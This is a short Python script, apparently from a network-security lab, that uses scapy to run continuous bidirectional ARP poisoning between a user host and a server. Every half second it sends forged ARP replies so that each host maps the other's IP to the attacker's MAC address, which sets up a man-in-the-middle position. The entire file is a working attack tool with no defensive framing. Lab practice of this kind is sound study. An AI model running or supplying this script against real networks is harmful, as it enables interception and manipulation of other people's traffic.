#!/usr/bin/python3
import time
from scapy.all import *

USER_IP = '10.96.3.10'
USER_MAC = '42:b5:d7:b6:2a:07'
SERVER_IP = '10.96.3.20'
SERVER_MAC = '3a:34:e9:49:83:e9'
ATTACKER_MAC = 'e6:f0:bd:4a:fd:5d'

# Spoof User: tell User (10.96.3.10) that Server (10.96.3.20) is at Attacker_MAC
pkt_to_user = Ether(dst=USER_MAC, src=ATTACKER_MAC) / ARP(
    op=2, hwsrc=ATTACKER_MAC, psrc=SERVER_IP, hwdst=USER_MAC, pdst=USER_IP
)

# Spoof Server: tell Server (10.96.3.20) that User (10.96.3.10) is at Attacker_MAC
pkt_to_server = Ether(dst=SERVER_MAC, src=ATTACKER_MAC) / ARP(
    op=2, hwsrc=ATTACKER_MAC, psrc=USER_IP, hwdst=SERVER_MAC, pdst=SERVER_IP
)

print(f"[*] Starting bidirectional ARP poisoning between User ({USER_IP}) and Server ({SERVER_IP})...")
while True:
    sendp(pkt_to_user, iface='eth0', verbose=False)
    sendp(pkt_to_server, iface='eth0', verbose=False)
    time.sleep(0.5)
